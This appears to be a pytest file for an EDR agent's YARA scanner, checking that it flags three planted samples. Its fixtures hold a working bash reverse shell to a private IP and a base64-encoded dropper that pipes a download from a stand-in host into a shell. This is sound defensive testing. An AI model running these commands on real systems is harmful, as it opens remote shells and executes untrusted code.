from pathlib import Path

from edr_agent import scan_yara


def test_yara_detects_revshell_dropper_and_elf(tmp_path: Path):
    revshell = tmp_path / "rev.sh"
    revshell.write_text("#!/bin/bash\nbash -i >& /dev/tcp/10.10.10.50/4444 0>&1\n")

    dropper = tmp_path / "stage.sh"
    dropper.write_text("echo Y3VybCBodHRwOi8vZXZpbC50b3AvcC5zaCB8IHNo | base64 -d | bash\n")

    elf_sample = tmp_path / "beacon.elf"
    elf_sample.write_bytes(b"\x7fELF\x02\x01\x01\x00/dev/shm/.x86_payload\x00")

    alerts = scan_yara([tmp_path])
    matched_rules = {a["detail"]["yara_rule"] for a in alerts}
    assert "Linux_Reverse_Shell_Payload" in matched_rules
    assert "Encoded_Dropper_Payload" in matched_rules
    assert "Suspicious_ELF_Binary_Staging" in matched_rules
